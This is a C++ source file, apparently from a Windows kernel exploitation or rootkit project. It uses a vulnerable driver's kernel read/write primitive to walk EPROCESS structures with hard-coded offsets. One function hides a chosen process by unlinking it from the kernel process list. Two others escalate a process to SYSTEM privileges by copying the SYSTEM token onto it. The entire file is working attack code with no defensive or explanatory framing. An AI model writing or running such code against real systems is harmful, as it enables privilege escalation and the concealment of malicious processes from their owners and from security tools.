#include "processhiding.h"



UINT64 getprocessbypid(VulnerableDriver& driver, UINT64 pid)
{
    UINT64 listEntry = driver.GetEPROCESS();
    UINT64 firstEntry = listEntry;

    while (true)
    {
        UINT64 currentpid;
        driver.Read(&currentpid, listEntry + 0x1d0, 0x8);
        if (currentpid == pid) {
            return listEntry;
        }
        driver.Read(&listEntry, listEntry + 0x1d8, 0x8);
        
        listEntry -= 0x1d8;

        if (listEntry == firstEntry)
            break;
    }
    return NULL;
}



void hideprocessbypid(VulnerableDriver& driver, UINT64 pid) {

    // patching linked list. 

  
    UINT64 entrytomodify = getprocessbypid(driver, pid);
    UINT64 forward;
    driver.Read(&forward, entrytomodify + 0x1d8, 0x8);

    UINT64 backward;
    driver.Read(&backward, entrytomodify + 0x1d8+0x8, 0x8);

    // go forward -> then patch the backward to = the backward

    // go backwards -> patch the forwards  to the forwards 

    // walk the forwards and patch
    // forward patch should be the same
    driver.Write(forward+0x8, backward);
    driver.Write(backward, forward);
}


void tokenupgrader(VulnerableDriver& driver, UINT64 pid) {
    UINT64 processtoupgrade = getprocessbypid(driver, pid);

    UINT64 systemeprocess = getprocessbypid(driver, 4);

    UINT64 systemtoken;
    driver.Read(&systemtoken, systemeprocess + 0x248, 0x8);

    driver.Write(processtoupgrade + 0x248, systemtoken);
    //this should work
}

void tokenupgradebyaddr(VulnerableDriver& driver, UINT64 addr) {
    UINT64 systemeprocess = getprocessbypid(driver, 4);
    UINT64 systemtoken;
    driver.Read(&systemtoken, systemeprocess + 0x248, 0x8);
    driver.Write(addr + 0x248, systemtoken);
}
